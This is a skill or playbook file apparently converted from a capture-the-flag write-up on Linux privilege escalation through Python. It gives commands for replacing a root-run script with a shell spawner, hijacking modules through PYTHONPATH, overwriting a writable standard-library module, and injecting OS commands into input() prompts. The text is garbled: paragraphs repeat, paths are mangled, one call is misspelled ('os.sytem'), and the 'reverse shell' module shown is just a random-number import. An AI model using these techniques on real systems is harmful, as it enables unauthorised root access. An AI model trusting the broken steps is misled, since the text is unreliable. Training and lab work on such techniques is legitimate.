---
id: challenge-python-privilege-escalation-375fbc
name: python privilege escalation
description: If the python script is under the current user's home directory, we can remove the script and create the new one with the same name. We can insert arbitrary code in the new script. For example,
category: pwn
triggers: [python privilege escalation, general, unknown, python, privilege, escalation]
tools: [netcat, python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-582bf471705b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# python privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-582bf471705b.json` (`TECH-5FF5A41FD131D6D6`)
**Source validation:** `imported`

## When to use

- python privilege escalation
- general
- Unknown

## Steps

### 1. Replace with Arbitrary Script

If the python script is under the current user's home directory, we can remove the script and create the new one with the same name. We can insert arbitrary code in the new script. For example,

```bash
sudo -l

(root) NOPASSWD: /usr/bin/python3 /home//example.py
```

### 2. Replace with Arbitrary Script (command 2)

If the python script is under the current user's home directory, we can remove the script and create the new one with the same name. We can insert arbitrary code in the new script. For example,

```bash
rm -rf /home//example.py
touch /home//example.py
```

### 3. Replace with Arbitrary Script (command 3)

If the python script is under the current user's home directory, we can remove the script and create the new one with the same name. We can insert arbitrary code in the new script. For example,

```python
import os;os.system('/bin/bash')
```

### 4. Module Hijacking

Assume the python script can be executed as root with SETENV,NOPASSWD. For example, With SETENV, we can change PYTHONPATH when executing the script, and insert malicious script to the module which is imported in the script. First off, check what module is imported in the python script (e.g. /opt/example.py here). We can forge the imported module. The content of the module is below. This is a script that executes reverse shell. Replace with your local ip address. After that, in another local term

```bash
sudo -l

(root) SETENV: NOPASSWD: /usr/bin/python3 /opt/example.py
```

### 5. Module Hijacking (command 2)

Assume the python script can be executed as root with SETENV,NOPASSWD. For example, With SETENV, we can change PYTHONPATH when executing the script, and insert malicious script to the module which is imported in the script. First off, check what module is imported in the python script (e.g. /opt/example.py here). We can forge the imported module. The content of the module is below. This is a script that executes reverse shell. Replace with your local ip address. After that, in another local term

```python
import random

print(random.randint(1, 8))
```

### 6. Module Hijacking (command 3)

Assume the python script can be executed as root with SETENV,NOPASSWD. For example, With SETENV, we can change PYTHONPATH when executing the script, and insert malicious script to the module which is imported in the script. First off, check what module is imported in the python script (e.g. /opt/example.py here). We can forge the imported module. The content of the module is below. This is a script that executes reverse shell. Replace with your local ip address. After that, in another local term

```bash
vim /tmp/random.py
```

### 7. Module Overriding

If the Python script contains a module that can be modified by current user, we can inject arbitrary code into the module. First, check what modules the Python script uses. Assume the “random” module is used in the script. Find the path of the module and check if it’s writable. If we know we can modify it, inject arbitrary code in this module. Assume the “random” module path is /usr/lib/python3.6/random.py. Then execute the Python script and we can spawn the root shell.

```bash
# example.py
import random
```

### 8. Module Overriding (command 2)

If the Python script contains a module that can be modified by current user, we can inject arbitrary code into the module. First, check what modules the Python script uses. Assume the “random” module is used in the script. Find the path of the module and check if it’s writable. If we know we can modify it, inject arbitrary code in this module. Assume the “random” module path is /usr/lib/python3.6/random.py. Then execute the Python script and we can spawn the root shell.

```bash
find / -name "random.py" 2>/dev/null
ls -al /usr/lib/python3.6/random.py
```

### 9. Module Overriding (command 3)

If the Python script contains a module that can be modified by current user, we can inject arbitrary code into the module. First, check what modules the Python script uses. Assume the “random” module is used in the script. Find the path of the module and check if it’s writable. If we know we can modify it, inject arbitrary code in this module. Assume the “random” module path is /usr/lib/python3.6/random.py. Then execute the Python script and we can spawn the root shell.

```python
# /usr/lib/python3.6/random.py
import os;os.sytem('/bin/bash')
```

### 10. OS Commands in input()

If you find the executable which is created in Python. For instance, You can enter OS commands in some input. For example,

```bash
./executable

Enter some input:
```

### 11. OS Commands in input() (command 2)

If you find the executable which is created in Python. For instance, You can enter OS commands in some input. For example,

```python
__import__('os').system('id')
```

### 12. OS Commands in input() (command 3)

If you find the executable which is created in Python. For instance, You can enter OS commands in some input. For example,

```bash
./executable

Enter some input: __import__('os').system('id')
```

## Placeholders to review

`NOPASSWD`, `SETENV`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
